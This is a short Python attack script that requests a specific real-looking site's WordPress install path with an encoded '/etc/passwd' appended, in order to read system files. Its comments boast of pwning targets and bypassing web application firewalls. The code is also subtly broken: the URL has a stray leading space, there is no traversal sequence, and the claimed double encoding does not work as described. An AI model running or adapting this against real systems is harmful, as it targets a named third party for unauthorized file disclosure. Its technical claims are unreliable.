import requests
from urllib.parse import quote

target = " https://kcaa.or.ke/cgi-bin/wp-admin/core/install.php"
malicious_path = "/etc/passwd"  # Change to whatever you want to pwn
encoded_path = quote(malicious_path.replace("/", "%2F"))  # Double-encode hell
url = f"{target}{encoded_path}"

headers = {"User-Agent": "Mozilla/5.0", "Range": f"bytes=0-1024"}  # Extra dirty to bypass WAFs

response = requests.get(url, headers=headers)
print(response.text)
